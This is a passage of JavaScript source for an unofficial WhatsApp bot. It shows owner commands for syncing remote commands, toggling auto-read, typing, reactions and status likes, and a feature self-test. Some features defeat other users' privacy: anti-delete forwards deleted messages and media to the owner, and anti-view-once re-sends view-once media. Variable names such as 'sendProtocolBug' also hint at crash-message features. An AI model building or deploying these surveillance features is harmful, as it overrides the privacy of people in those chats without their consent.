      pipeIndex: undefined,
      pisces: undefined,
      pix_fmt: undefined,
      player: undefined,
      players: undefined,
      png: undefined,
      pngBuffer: undefined,
      poems: undefined,
      poll: undefined,
      pollOptions: undefined,
      pollParts: undefined,
      pollQuestion: undefined,
      pos: undefined,
      position: undefined,
      possibleTarget: undefined,
      ppUrl: undefined,
      ppUrl2: undefined,
      prefix,
      premiumUsers: undefined,
      prepareWAMessageMedia,
      preparedImage: undefined,
      presences: undefined,
      printQRInTerminal: undefined,
      promoteError: undefined,
      proto,
      protocolMessage,
      protocolMsg: undefined,
      proxyResponse: undefined,
      ptt: undefined,
      publicMode: undefined,
      purple: undefined,
      purpose: undefined,
      pushname: undefined,
      q: undefined,
      q5Type: undefined,
      qrTimeout: undefined,
      quality: undefined,
      query: undefined,
      questions: undefined,
      quoted: undefined,
      quoted2: undefined,
      quoted3: undefined,
      quoted4: undefined,
      quoted5: undefined,
      quotedBP: undefined,
      quotedContent: undefined,
      quotedCopy: undefined,
      quotedDel: undefined,
      quotedEnh: undefined,
      quotedFwd: undefined,
      quotedKey: undefined,
      quotedMsg: undefined,
      quotedRBG: undefined,
      quotedReact: undefined,
      quotedVV: undefined,
      quotes2: undefined,
      qz: undefined,
      qzId: undefined,
      r: undefined,
      ram: undefined,
      randomMember: undefined,
      rank2: undefined,
      ranks: undefined,
      rate: undefined,
      rateData: undefined,
      rateRes: undefined,
      raw: undefined,
      rawSha: undefined,
      react: undefined,
      reason: undefined,
      reasonText: undefined,
      record: undefined,
      recursive: undefined,
      red: undefined,
      ref: undefined,
      regex: undefined,
      registerFont: undefined,
      reject: undefined,
      remaining: undefined,
      reminderOffsetSec: undefined,
      remoteJid: undefined,
      removed: undefined,
      renderBlinkingVideoWithFfmpeg: undefined,
      renderBoard: undefined,
      renderLargerThumbnail: undefined,
      replies: undefined,
      reply,
      repoText: undefined,
      reportText: undefined,
      req: undefined,
      reqText: undefined,
      requestOptions: undefined,
      requests: undefined,
      requests2: undefined,
      requests3: undefined,
      requests4: undefined,
      require,
      getMzaziApiKey,
      getSetting,
      res: undefined,
      resetWarn,
      resolve: undefined,
      response: undefined,
      responseType: undefined,
      result: undefined,
      result2: undefined,
      result3: undefined,
      result4: undefined,
      resultMsg: undefined,
      results: undefined,
      returnak: undefined,
      returneak: undefined,
      returnk: undefined,
      reuploadRequest: undefined,
      rgba: undefined,
      riddles: undefined,
      roasts: undefined,
      rock: undefined,
      roundRect: undefined,
      route: undefined,
      row: undefined,
      rows: undefined,
      rpsEmojis: undefined,
      rpsId: undefined,
      rpsWins: undefined,
      runtime,
      s: undefined,
      sad: undefined,
      sagittarius: undefined,
      samples: undefined,
      saveBP: undefined,
      saveCreds: undefined,
      saveDB,
      saveErr: undefined,
      saveJSON,
      savePath: undefined,
      saveSessionPaid,
      scId: undefined,
      scanLengths: undefined,
      scansSidecar: undefined,
      sciFacts: undefined,
      scissors: undefined,
      score: undefined,
      scorpio: undefined,
      scrambleWords: undefined,
      scrambled: undefined,
      search: undefined,
      searchCommands: undefined,
      searchResult: undefined,
      second: undefined,
      seconds: undefined,
      secret: undefined,
      secs: undefined,
      sections: undefined,
      selectableCount: undefined,
      selected: undefined,
      selfMode: undefined,
      sendBufferBug: undefined,
      sendLocationBug: undefined,
      sendProtocolBug: undefined,
      sendReport: undefined,
      sender,
      senderNum,
      senderNumber,
      sendnumb,
      sent: undefined,
      serverMessageId: undefined,
      sessionData: undefined,
      sessionDir: undefined,
      sessionFile,
      sessionId: undefined,
      sessionPaidUsers,
      sessionPath: undefined,
      setBotName,
      setChatbotStatus,
      setGroupSetting,
      setToggle,
      settings: undefined,
      settingsCommands: undefined,
      settingsPath,
      sg: undefined,
      sha1hash: undefined,
      sha256hash: undefined,
      shizokeys: undefined,
      short: undefined,
      shouldReconnect: undefined,
      show: undefined,
      showAdAttribution: undefined,
      showMenu: undefined,
      shuffle: undefined,
      side: undefined,
      sideEffects: undefined,
      sides: undefined,
      size: undefined,
      sleep: undefined,
      slice: undefined,
      songInfo: undefined,
      sourceUrl: undefined,
      sp: undefined,
      spRes: undefined,
      spawn: undefined,
      speed: undefined,
      src: undefined,
      srcMatch: undefined,
      ss: undefined,
      ss2: undefined,
      ssB: undefined,
      ssPath: undefined,
      ssPath2: undefined,
      ssPathB: undefined,
      ssUrl: undefined,
      stages: undefined,
      stamp: undefined,
      stanzaId: undefined,
      star: undefined,
      stars: undefined,
      start: undefined,
      startPing: undefined,
      startTime,
      startY: undefined,
      startedAt: undefined,
      startedBy: undefined,
      state: undefined,
      status: undefined,
      statusCode: undefined,
      statusColor: undefined,
      statusEmoji: undefined,
      statusSourceType: undefined,
      statusText2: undefined,
      sticker: undefined,
      stickerBuffer: undefined,
      stickerEmoji: undefined,
      stickerId: undefined,
      stickerMessage: undefined,
      stickerMsg: undefined,
      stickerSentTs: undefined,
      storage: undefined,
      stories: undefined,
      str: undefined,
      stream: undefined,
      string: undefined,
      sub: undefined,
      sub1: undefined,
      sub10: undefined,
      sub2: undefined,
      sub3: undefined,
      sub4: undefined,
      sub5: undefined,
      sub6: undefined,
      sub7: undefined,
      sub8: undefined,
      sub9: undefined,
      substanceName: undefined,
      succeeded: undefined,
      sym: undefined,
      symbols: undefined,
      synData: undefined,
      synRes: undefined,
      synonyms: undefined,
      t: undefined,
      t1: undefined,
      t2: undefined,
      tagMsg: undefined,
      tagTxt: undefined,
      target: undefined,
      targetBlock: undefined,
      targetDel: undefined,
      targetDm: undefined,
      targetGroupId: undefined,
      targetJid: undefined,
      targetJid2: undefined,
      targetJid3: undefined,
      targetMsg: undefined,
      targetName: undefined,
      targetNgl: undefined,
      targetNormal: undefined,
      targetNum: undefined,
      targetNum2: undefined,
      targetNum3: undefined,
      targetNumber: undefined,
      targetSticker: undefined,
      targetUnblock: undefined,
      taurus: undefined,
      teks: undefined,
      telegErr: undefined,
      temp: undefined,
      tempDir: undefined,
      tempFile: undefined,
      tempPath: undefined,
      text,
      text2: undefined,
      think: undefined,
      thumbnail: undefined,
      thumbnailBuffer: undefined,
      time: undefined,
      timeMs: undefined,
      timeStr: undefined,
      timeZone: undefined,
      timeZoneName: undefined,
      timeout: undefined,
      timeoutId: undefined,
      timer: undefined,
      title: undefined,
      tmpDir: undefined,
      tmpIn: undefined,
      tmpOut: undefined,
      to: undefined,
      toRemove: undefined,
      toVN: undefined,
      todGame: undefined,
      todId: undefined,
      today: undefined,
      top: undefined,
      total: undefined,
      totalCommands: undefined,
      totalGroups: undefined,
      totalMem: undefined,
      totalUsers: undefined,
      translatte: undefined,
      tries: undefined,
      triesLeft: undefined,
      truncated: undefined,
      truths: undefined,
      tttId: undefined,
      turn: undefined,
      txt: undefined,
      txt6: undefined,
      type,
      typing: undefined,
      tzDate: undefined,
      tzFormatted: undefined,
      u: undefined,
      uniqueCases: undefined,
      unknown: undefined,
      unmTarget: undefined,
      update: undefined,
      updated: undefined,
      upload: undefined,
      uptime: undefined,
      uptimeSeconds: undefined,
      uptimeStr: undefined,
      uptimeString: undefined,
      url: undefined,
      url5: undefined,
      useMultiFileAuthState: undefined,
      used: undefined,
      used2: undefined,
      used3: undefined,
      usedApi: undefined,
      usedMem: undefined,
      usedWords: undefined,
      user: undefined,
      userAns: undefined,
      userChoice: undefined,
      userJid: undefined,
      userNumber: undefined,
      username: undefined,
      utc: undefined,
      utilityCommands: undefined,
      uuidVal: undefined,
      v: undefined,
      v5: undefined,
      vOnceType: undefined,
      val: undefined,
      validImgModes: undefined,
      validMembers: undefined,
      validModes: undefined,
      validReasons: undefined,
      validStickerModes: undefined,
      validTypes: undefined,
      value: undefined,
      valueText: undefined,
      values: undefined,
      vaporResult: undefined,
      vcName: undefined,
      vcNum: undefined,
      vcard: undefined,
      vcard2: undefined,
      verses: undefined,
      version,
      vf: undefined,
      vidApi: undefined,
      video: undefined,
      videoBuffer: undefined,
      videoBuffer2: undefined,
      videoFormat: undefined,
      videoId: undefined,
      videoRes: undefined,
      videoUrl: undefined,
      videoUrl2: undefined,
      video_url: undefined,
      videos: undefined,
      viewOnce: undefined,
      viewOnceMessage: undefined,
      views: undefined,
      virgo: undefined,
      vn: undefined,
      w: undefined,
      wCount: undefined,
      warn: undefined,
      warnCount: undefined,
      warnings: undefined,
      warns: undefined,
      warns2: undefined,
      wasAlreadyMapped: undefined,
      waveform: undefined,
      wcId: undefined,
      weekday: undefined,
      wg: undefined,
      white: undefined,
      width: undefined,
      wikiData: undefined,
      wikiRes: undefined,
      will: undefined,
      win32: undefined,
      wind: undefined,
      wins: undefined,
      word: undefined,
      wordList: undefined,
      words2: undefined,
      writeExifVid: undefined,
      wrong: undefined,
      wrongLetters: undefined,
      wyrs: undefined,
      x: undefined,
      y: undefined,
      year: undefined,
      yellow: undefined,
      ytdl: undefined,
      yts,
      yts2: undefined,
      yts3: undefined,
      yuv420p: undefined,
      z: undefined,
      zA: undefined,
      zalgoChars: undefined,
      helpers: undefined,
      // MZAZI site API — for Download/AI commands (settings.js)
      mzaziSiteUrl: config.mzaziSiteUrl || "https://mzazi.shop",
      mzaziApiKey: config.mzaziApiKey || "",
      // LID → phone-number resolution (Linked IDs)
      resolveJid,
      lidToPn,
      // Interactive button messages (gifted-btns)
      sendButtons,
      sendInteractiveMessage,
    });

    // ── Which bot is this? ─────────────────────────────────────────────────────
    // On the WhatsApp side there is no Telegram user to ask, so the session that
    // received the message decides — an XMD device speaks XMD's commands. That is
    // the correct answer, and it is the only signal available.
    //
    // Wrapped defensively on purpose: if the session number cannot be resolved,
    // this falls back to the primary profile instead of throwing. An exception
    // here would take out every imported command at once, which is a far worse
    // failure than a command appearing on the wrong bot.
    let profileId = null;
    try {
      profileId = profiles.forSession(botPhoneNum);
    } catch (e) {
      profileId = null;
    }

    if (command === "synccmd" || command === "sync") {
      if (!isOwner) return mzazireply("❌ Owner only.");
      await mzazireply("⏳ Importing commands from the shared database...");
      const r = await syncRemoteCommands();
      if (r.ok) return mzazireply(`✅ Imported ${r.data.commands.length} commands from the shared database.`);
      return mzazireply(`❌ Import failed: ${r.error}`);
    }

    if (command === "remote") {
      const status = getRemoteStatus();
      if (!status.keyConfigured) {
        return mzazireply('❌ DATABASE_URL is not set — the bot cannot import commands from the shared Neon database.');
      }
      const list = listRemoteCommands(profileId);
      if (list.length === 0) return mzazireply(`📭 No commands for this bot yet.\n\nSync with: ${prefix}synccmd`);
      const lines = list.map((c) => `• ${prefix}${c.name}${c.ownerOnly ? " 🔒" : ""} — ${c.description}`).join("\n");
      return mzazireply(
        `🌐 *Remote Commands* (${list.length})\n\n${lines}\n\n` +
        `Last sync: ${status.syncedAt || "never"}` +
        (status.lastError ? `\n⚠️ Last sync error: ${status.lastError}` : "")
      );
    }

    // ── .commands — every command the bot can run ─────────────────────────────
    // The curated menus list ~200 of the 1269 registry commands; the rest were
    // reachable only if you already knew the name. lib/menus.js renders the
    // catalogue from the LIVE registry, so this cannot drift from what the bot
    // can actually execute: no argument = index, a category = a page of it,
    // anything else = a search.
    if (command === "commands" || command === "cmds" || command === "allcommands" || command === "catalog") {
      const list = listRemoteCommands(profileId);
      if (!list.length) {
        return mzazireply(
          `📭 The command registry is empty.\n\n` +
          `Sync with: ${prefix}synccmd` +
          (getRemoteStatus().lastError ? `\n⚠️ ${getRemoteStatus().lastError}` : "")
        );
      }
      const text = menus.renderCatalog({
        commands: list,
        query: String(args[0] || ""),
        page: Number(args[1]) || 1,
        prefix,
      });
      if (!text) return mzazireply("📭 Nothing to list yet.");
      return mzazireply(text);
    }

    // ── Anti-delete switch (engine command) ────────────────────────────────────
    // Lives here rather than in the registry because its wording and its default
    // are part of the behaviour below: monitoring is ON until a chat opts out,
    // and reports go to the OWNER'S number, not back to the sender. A registry
    // row of the same name (see bot_commands, profile xmd) is shadowed by this
    // handler — it is safe to delete that row, this one keeps working.
    if (command === "antidelete") {
      if (!isOwner && !isAdmin) return mzazireply("❌ Admins/Owner only!");

      const adWant = String(args[0] || "").toLowerCase();
      const adCurrent = isGroup
        ? getGroupSettings(sender).antidelete !== false
        : loadJSON(sessionFile("dm_settings.json"), {})[sender]?.antidelete !== false;

      if (adWant === "on" || adWant === "off") {
        const adOn = adWant === "on";
        if (isGroup) {
          setGroupSetting(sender, "antidelete", adOn);
        } else {
          const _dmFile = sessionFile("dm_settings.json");
          const _dmAll = loadJSON(_dmFile, {});
          if (!_dmAll[sender]) _dmAll[sender] = {};
          _dmAll[sender].antidelete = adOn;
          saveJSON(_dmFile, _dmAll);
        }
        return mzazireply(adOn
          ? `🗑️ *ANTI-DELETE ON*\n\nDeleted messages and media in this chat are forwarded to the owner's number (+${botPhoneNum}).`
          : `🗑️ *ANTI-DELETE OFF*\n\nDeletions in this chat are no longer reported.`);
      }

      return mzazireply(
        `🗑️ *ANTI-DELETE:* ${adCurrent ? "✅ ON" : "❌ OFF"}\n\n` +
        `Deleted messages and media from this chat are sent to the owner's number (+${botPhoneNum}).\n` +
        `Text is forwarded with the sender, chat, type and time; images, video, voice notes, stickers and documents are re-sent with them.\n\n` +
        `• ${prefix}antidelete on\n` +
        `• ${prefix}antidelete off`
      );
    }

    // ── Presence + reaction switches (engine commands) ─────────────────────────
    // Read by handlePresenceAndReactions(), which runs on every incoming message.
    // These shadow same-named rows in bot_commands (profile xmd): those rows did
    // write the same session files, but `.autorecording` reported `.autotyping`'s
    // state and nothing anywhere read `autoreact` at all — so the switch flipped
    // and no code listened. The engine owns all three now; the registry rows are
    // safe to delete.
    if (command === "autotyping" || command === "autorecording" || command === "autoreact") {
      if (!isOwner) return mzazireply("❌ Owner only!");
      const _want = String(args[0] || "").toLowerCase();

      // `.autoreact on 🔥` — the emoji travels with the switch.
      if (command === "autoreact" && _want === "on" && args[1]) {
        const _picked = String(args[1]).trim();
        saveJSON(sessionFile("autoreact.json"), { enabled: true, emoji: _picked });
        return mzazireply(`⚡ *AUTO-REACT ON* — every incoming message now gets ${_picked}.`);
      }

      if (_want !== "on" && _want !== "off") {
        if (command === "autotyping") {
          return mzazireply(
            `⌨️ *AUTO-TYPING:* ${getToggle("autotyping").enabled ? "✅ ON" : "❌ OFF"}\n\n` +
            `Shows "typing…" in a chat as soon as a message arrives — commands and ordinary chat alike — ` +
            `and keeps it up while the chat stays active.\n\n` +
            `Usage: ${prefix}autotyping on|off`
          );
        }
        if (command === "autorecording") {
          return mzazireply(
            `🎙️ *AUTO-RECORDING:* ${getToggle("autorecording").enabled ? "✅ ON" : "❌ OFF"}\n\n` +
            `Shows "recording audio…" instead of "typing…" on every incoming message. ` +
            `While it is on it takes precedence over auto-typing, since a chat can only show one state.\n\n` +
            `Usage: ${prefix}autorecording on|off`
          );
        }
        const _ar = getToggle("autoreact");
        return mzazireply(
          `⚡ *AUTO-REACT:* ${_ar.enabled ? "✅ ON" : "❌ OFF"} ${_ar.emoji || "⚡"}\n\n` +
          `Reacts to every incoming message in the chat — not only commands.\n\n` +
          `Usage: ${prefix}autoreact on|off [emoji]`
        );
      }

      if (command === "autoreact") {
        const _ar = getToggle("autoreact");
        saveJSON(sessionFile("autoreact.json"), {
          enabled: _want === "on",
          ...(_ar.emoji ? { emoji: _ar.emoji } : {}),
        });
        return mzazireply(_want === "on"
          ? `⚡ *AUTO-REACT ON* — every incoming message gets ${_ar.emoji || "⚡"}.`
          : "⚡ *AUTO-REACT OFF*.");
      }

      setToggle(command, _want === "on");
      return mzazireply(
        command === "autotyping"
          ? (_want === "on"
            ? `⌨️ *AUTO-TYPING ON* — "typing…" now shows on every incoming message.`
            : "⌨️ *AUTO-TYPING OFF*.")
          : (_want === "on"
            ? `🎙️ *AUTO-RECORDING ON* — "recording audio…" now shows on every incoming message.`
            : "🎙️ *AUTO-RECORDING OFF*.")
      );
    }

    // ── .update — what changed in this bot ────────────────────────────────────
    // Data-driven: data/changelog.json, newest first. It is readable by everyone
    // — a changelog is not internals — but it is capped, because a command that
    // can print an unbounded list is a command that floods a chat. Editing the
    // JSON is the whole release process; nothing here needs to change.
    if (command === "update" || command === "updates" || command === "changelog") {
      const log = loadJSON("./data/changelog.json", null);
      const releases = Array.isArray(log?.releases) ? log.releases.filter((r) => r && r.date) : [];
      const wantAll = ["all", "full", "list"].includes(String(args[0] || "").toLowerCase());

      if (!releases.length) {
        return mzazireply(
          `🔄 *WHAT'S NEW*\n\n` +
          `No updates recorded yet — data/changelog.json is missing or empty.`
        );
      }

      const line = "━━━━━━━━━━━━━━━━━━━━";
      const shown = wantAll ? releases.slice(0, 5) : releases.slice(0, 1);
      const blocks = shown.map((rel) => {
        const items = (Array.isArray(rel.items) ? rel.items : [])
          .slice(0, 12)
          .map((t) => `✅ ${String(t).trim()}`)
          .join("\n");
        return `📅 *${rel.date}*${rel.title ? ` — ${rel.title}` : ""}\n\n${items}`;
      });

      const more = releases.length > shown.length
        ? `\n\n_Type ${prefix}${command} all for the full list (${releases.length} releases)._`
        : "";

      return mzazireply(
        `🔄 *WHAT'S NEW IN ${String(botName || "MZAZI XMD").toUpperCase()}*\n` +
        `${line}\n` +
        blocks.join(`\n\n${line}\n`) +
        more
      );
    }

    // ── Anti-view-once, group chat ─────────────────────────────────────────────
    // Writes the SAME per-group switch that the .antiviewonce registry command
    // writes and that the block further up reads, so the two can never disagree
    // about where the state lives. Group-only and admins/owner, matching it.
    if (command === "antiviewoncegc") {
      if (!isGroup) return mzazireply("❌ Group only!");
      if (!isAdmin && !isOwner) return mzazireply("❌ Admins/Owner only!");

      const avWant = String(args[0] || "").toLowerCase();
      const avOn = getGroupSettings(sender).antiviewonce === true;

      if (avWant !== "on" && avWant !== "off") {
        return mzazireply(
          `👁️ *ANTI-VIEW-ONCE (group)*\n\n` +
          `Status: ${avOn ? "🟢 ON" : "🔴 OFF"}\n\n` +
          `• ${prefix}antiviewoncegc on\n` +
          `• ${prefix}antiviewoncegc off\n\n` +
          `When ON, a view-once image, video or voice note sent in this group is opened ` +
          `and re-sent here, so it stops disappearing.`
        );
      }

      setGroupSetting(sender, "antiviewonce", avWant === "on");
      return mzazireply(
        avWant === "on"
          ? "👁️ *ANTI-VIEW-ONCE ON* — view-once media sent here is opened and re-sent in this group."
          : "🔴 *ANTI-VIEW-ONCE OFF* — view-once media is left untouched."
      );
    }

    // ── .alltest — exercise every feature of settings/MessageBuilderNew.js ──────
    // One command, every feature, and a report of what worked. Each group has its
    // own try/catch so a single failure cannot stop the rest, and the library is
    // required LAZILY: it exists only on the server, so a missing settings/ must
    // break this command and nothing else. .alltest <group> runs just one.
    if (command === "alltest") {
      if (!isOwner) return mzazireply("❌ Owner only.");

      let MB;
      try {
        MB = require("./settings/MessageBuilderNew");
      } catch (e) {
        return mzazireply(`❌ Could not load settings/MessageBuilderNew.js\n${e.message}`);
      }

      const { Button, ButtonV2, Carousel, AIRich, Toolkit, Quick } = MB;
      const only = String(args[0] || "").toLowerCase();
      const want = (name) => !only || only === name;
      const results = [];
      const run = async (label, fn) => {
        try {
          await fn();
          results.push(`✅ ${label}`);
        } catch (e) {
          results.push(`❌ ${label}\n    ${String(e.message).slice(0, 140)}`);
        }
      };

      const started = Date.now();

      // ── 1. Toolkit ──────────────────────────────────────────────────────────
      if (want("toolkit")) await run("Toolkit", async () => {
        Toolkit.truncate("x".repeat(60), 20);
        const parts = Toolkit.splitText("word ".repeat(400), 120);
        if (!Array.isArray(parts) || parts.length < 2) throw new Error("splitText did not split");
        if (Toolkit.isHttpUrl("not a url")) throw new Error("isHttpUrl false positive");
        if (Toolkit.safeJson("{ broken", null) !== null) throw new Error("safeJson did not fall back");
        Toolkit.stringifyEscaped({ emoji: "❤️", ok: true });
        Toolkit.extractIE("**bold** `code` [site](https://a.com)");
        await Toolkit.resolveMedia(mzazi, "./media/menu.jpg", "image", { result: "url" });
      });

      // ── 2. Button — the proven feature set ──────────────────────────────────
      if (want("button")) await run("Button (core)", async () => {
        const b = new Button(mzazi);
        await b.addBanner("./media/menu.jpg");
        b.setTitle("ALLTEST — Button")
          .setSubtitle("every core helper in one card")
          .setBody("Built by .alltest");
        b.addSectionHeader("Rich text")
          .addSuccess("addSuccess")
          .addWarning("addWarning")
          .addError("addError")
          .addInfo("addInfo")
          .addDivider()
          .addBulletList(["addBulletList 1", "addBulletList 2"])
          .addQuote("addQuote");
        b.addButtonRow([{ label: "📜 Menu", tool_call_id: "menu" }, { label: "🏓 Ping", tool_call_id: "ping" }]);
        b.addReply("Reply", "alltest_reply")
          .addUrl("Open site", "https://mzazi.shop")
          .addCopy("Copy code", "MZAZI")
          .addCall("Call us", "+254700000000")
          .addLocation()
          .addReminder("Remind me", "alltest_remind")
          .addCancelReminder("Cancel", "alltest_cancel")
          .addAddress("Share address")
          .addBrandedFooter();
        await b.send(sender);
      });

      // ── 3. Button — the flows added to the library ──────────────────────────
      if (want("flows")) await run("Button (new flows)", async () => {
        const b = new Button(mzazi);
        b.setTitle("ALLTEST — new flows").setBody("addRawButton + 4 native flows");
        b.addRawButton("quick_reply", { display_text: "addRawButton", id: "alltest_raw" })
          .addPaymentRequest({ total_amount: 100, note: "alltest", reference_id: "alltest-1" })
          .addCatalog({ business_phone_number: "254700000000" })
          .addMultiProduct({ business_phone_number: "254700000000", products: [] })
          .addFlow({ flow_id: "000000000000000000", flow_cta: "Open flow" });
        await b.send(sender);
      });

      // ── 4. ButtonV2 ─────────────────────────────────────────────────────────
      if (want("v2")) await run("ButtonV2", async () => {
        const v = new ButtonV2(mzazi);
        v.setTitle("ALLTEST — ButtonV2").setBody("buttonsMessage with a thumbnail");
        await v.setThumbnail("./media/menu.jpg");
        v.addButton("Option A", "alltest_a").addButton("Option B", "alltest_b");
        await v.send(sender);
      });

      // ── 5. Carousel ─────────────────────────────────────────────────────────
      if (want("carousel")) await run("Carousel", async () => {
        const cards = [];
        for (const n of [1, 2]) {
          const c = new Button(mzazi);
          await c.setImage("./media/menu.jpg");
          c.setTitle(`Card ${n}`).setBody(`Carousel card ${n}`);
          c.addReply(`Pick ${n}`, `alltest_card_${n}`);
          cards.push(await c.toCard());
        }
        const car = new Carousel(mzazi);
        car.addCard(cards);
        await car.send(sender);
      });

      // ── 6. AIRich ───────────────────────────────────────────────────────────
      if (want("rich")) await run("AIRich", async () => {
        const r = new AIRich(mzazi);
        r.setResponseId(`alltest-${Date.now()}`);
        r.addText("ALLTEST — AIRich. Markdown, `code`, [link](https://mzazi.shop).");
        r.addFOAText("addFOAText");
        r.addCode("javascript", "console.log('alltest');");
        r.addTable([["Feature", "Status"], ["addTable", "ok"], ["addCode", "ok"]]);
        r.addSource(["https://mzazi.shop"]);
        await r.send(sender);
      });

      // ── 7. the Toolkit utilities added in this round ────────────────────────
      if (want("utils")) await run("Toolkit (new utilities)", async () => {
        if (Toolkit.chunk([1, 2, 3, 4, 5], 2).length !== 3) throw new Error("chunk");
        if (Toolkit.toJid("254712") !== "254712@s.whatsapp.net") throw new Error("toJid");
        if (Toolkit.numberFromJid("254712:3@s.whatsapp.net") !== "254712") throw new Error("numberFromJid");
        if (Toolkit.humanDuration(95000) !== "1m 35s") throw new Error("humanDuration");
        if (Toolkit.clamp(99, 0, 10) !== 10) throw new Error("clamp");
        if (!Toolkit.bold("x").startsWith("*")) throw new Error("bold");
        if (!Toolkit.randomId("t-").startsWith("t-")) throw new Error("randomId");
        Toolkit.escapeMarkdown("*x* _y_");
        await Toolkit.sleep(1);
      });

      // ── 8. the extra flows (names not verified against a live client) ───────
      if (want("flows2")) await run("Button (extra flows)", async () => {
        const b = new Button(mzazi);
        b.setTitle("ALLTEST — extra flows").setBody("7 further native flows");
        b.addPaymentInfo()
          .addOrderStatus({ reference_id: "alltest" })
          .addProductInquiry({ product_id: "0", business_phone_number: "254700000000" })
          .addNewsletterFollow({ newsletter_jid: "120363430368431358@newsletter" })
          .addCallPermission({ call_type: "audio" })
          .addMetaAi({ prompt: "alltest" })
          .addDocumentPicker();
        await b.send(sender);
      });

      // ── 9. Quick — the message types the library never wrapped ──────────────
      if (want("quick")) await run("Quick (poll/location/contact/sticker/event)", async () => {
        const q = new Quick(mzazi);
        await q.poll(sender, { name: "ALLTEST poll", values: ["One", "Two", "Three"], selectableCount: 1 });
        await q.location(sender, { degreesLatitude: -1.286389, degreesLongitude: 36.817223, name: "Nairobi", address: "Kenya" });
        await q.contact(sender, {
          displayName: "MZAZI",
          contacts: [{
            displayName: "MZAZI Support",
            vcard: "BEGIN:VCARD\\nVERSION:3.0\\nFN:MZAZI Support\\nTEL;type=CELL;type=VOICE;waid=254700000000:+254700000000\\nEND:VCARD",
          }],
        });
        await q.sticker(sender, "./media/menu.jpg");
        await q.event(sender, {
          name: "ALLTEST event",
          description: "sent by .alltest",
          startDate: new Date(Date.now() + 86400000),
          endDate: new Date(Date.now() + 90000000),
        });
        await q.react(sender, m.key, "🧪");
      });

      const secs = ((Date.now() - started) / 1000).toFixed(1);
      const passed = results.filter((r) => r.startsWith("✅")).length;
      return mzazireply(
        `🧪 *ALLTEST* — ${passed}/${results.length} groups ok in ${secs}s\n\n` +
        results.join("\n") +
        (only ? "" : "\n\nGroups: toolkit, button, flows, v2, carousel, rich, utils, flows2, quick")
      );
    }

    // ── Auto status: view / like / like-emoji ──────────────────────────────────
    // These flip the switches the "AUTO STATUS VIEW & LIKE" engine further up this
    // file already reads, so the commands and the engine can never disagree about
    // where the state lives: autostatus.json for viewing, autolike.json for
    // reacting, and statusSettings.json for the emoji. Engine commands, like
    // .synccmd — they never enter the website's command registry.
    if (command === "autoviewstatus" || command === "autostatus") {
      if (!isOwner) return mzazireply("❌ Owner only.");
      const viewOn = getToggle("autostatus").enabled === true;
      const viewWant = String(args[0] || "").toLowerCase();

      if (!viewWant) {
        return mzazireply(
          `👁️ *Auto view status*\n\n` +
          `Status: ${viewOn ? "🟢 ON" : "🔴 OFF"}\n\n` +
          `• ${prefix}autoviewstatus on\n` +
          `• ${prefix}autoviewstatus off`
        );
      }
      if (viewWant !== "on" && viewWant !== "off") {
        return mzazireply(`❌ Use *${prefix}autoviewstatus on* or *${prefix}autoviewstatus off*.`);
      }

      setToggle("autostatus", viewWant === "on");
      return mzazireply(
        viewWant === "on"
          ? "✅ *Auto view status is ON* — every incoming status will be marked read."
          : "🔴 *Auto view status is OFF.*"
      );
    }

    if (command === "autolikestatus" || command === "autolike") {
      if (!isOwner) return mzazireply("❌ Owner only.");
      const likeOn = getToggle("autolike").enabled === true;
      const likeWant = String(args[0] || "").toLowerCase();
      const likeSet = resolveEmojiList(loadJSON(sessionFile("statusSettings.json"), {}));
      const likeEmoji = likeSet.join(" ");
      const likeEmojiNote = likeSet.length > 1 ? `${likeSet.length} emojis, rotating` : "one emoji";

      if (!likeWant) {
        return mzazireply(
          `❤️ *Auto like status*\n\n` +
          `Status: ${likeOn ? "🟢 ON" : "🔴 OFF"}\n` +
          `Emoji: ${likeEmoji}\n` +
          `(${likeEmojiNote})\n\n` +
          `• ${prefix}autolikestatus on\n` +
          `• ${prefix}autolikestatus off\n` +
          `• ${prefix}setautolikeemoji 🔥❤️😍`
        );
      }
      if (likeWant !== "on" && likeWant !== "off") {
        return mzazireply(`❌ Use *${prefix}autolikestatus on* or *${prefix}autolikestatus off*.`);
      }

      setToggle("autolike", likeWant === "on");
      return mzazireply(
        likeWant === "on"
          ? `✅ *Auto like status is ON* — reacting with ${likeSet.length > 1 ? `a different one each status: ${likeEmoji}` : likeEmoji}.`
          : "🔴 *Auto like status is OFF.*"
      );
    }

    if (command === "setautolikeemoji") {
      if (!isOwner) return mzazireply("❌ Owner only.");
      const emojiPath = sessionFile("statusSettings.json");
      const emojiCfg = loadJSON(emojiPath, {});
      const emojiArg = args.join(" ").trim();

      if (!emojiArg) {
        const current = resolveEmojiList(emojiCfg);
        return mzazireply(
          `😀 *Auto-like emojis*\n\n` +
          `Current: ${current.join(" ")}\n` +
          `(${current.length > 1 ? "rotating — a different one on each status" : "single emoji"})\n\n` +
          `• ${prefix}setautolikeemoji 🔥 — one emoji\n` +
          `• ${prefix}setautolikeemoji 🔥❤️😍 — rotate through these\n` +
          `• ${prefix}setautolikeemoji reset — back to the default set`
        );
      }

      if (/^(reset|default)$/i.test(emojiArg)) {
        const defaults = DEFAULT_EMOJI_SET.slice();
        saveJSON(emojiPath, { emoji: defaults[0], emojis: defaults });
        return mzazireply(
          `✅ *Auto-like emojis reset* — rotating through ${defaults.join(" ")}`
        );
      }

      // WhatsApp takes exactly one emoji per reaction and rejects anything else
      // silently, so the input is split into single emojis here and anything that
      // is not one is dropped — where the person can see why — instead of failing
      // later with nothing to show for it. A single emoji still means a single
      // emoji; variety is opt-in by sending more than one.
      const list = parseEmojiList(emojiArg);
      if (!list.length) {
        return mzazireply(
          `❌ No emoji in that.\n\n` +
          `Send one or more emojis and nothing else — e.g. ${prefix}setautolikeemoji 🔥❤️😍`
        );
      }

      // `emoji` is kept as the first entry so an older build still reads something.
      saveJSON(emojiPath, { emoji: list[0], emojis: list });

      const likeEnabled = getToggle("autolike").enabled === true;
      return mzazireply(
        (list.length > 1
          ? `✅ *Auto-like emojis set* — rotating through ${list.join(" ")}`
          : `✅ *Auto-like emoji set to ${list[0]}*`) +
        (likeEnabled ? "" : `\n\n⚠️ Auto-like is OFF — turn it on with ${prefix}autolikestatus on`)
      );
    }

    // ── Auto read ─────────────────────────────────────────────────────────────
    // Marks incoming chats read the moment they land. The switch is read by the
    // messages.upsert listener in whatsapp.js, beside the status engine, for the
    // same reason: a message is not a command, and waiting for case.js left the
    // ticks grey behind the chat logger, anti-delete and the session-mode checks.
    if (command === "autoread") {
      if (!isOwner) return mzazireply("❌ Owner only.");
      const readOn = getToggle("autoread").enabled === true;
      const readWant = String(args[0] || "").toLowerCase();

      if (!readWant) {
        return mzazireply(
          `👀 *Auto read*\n\n` +
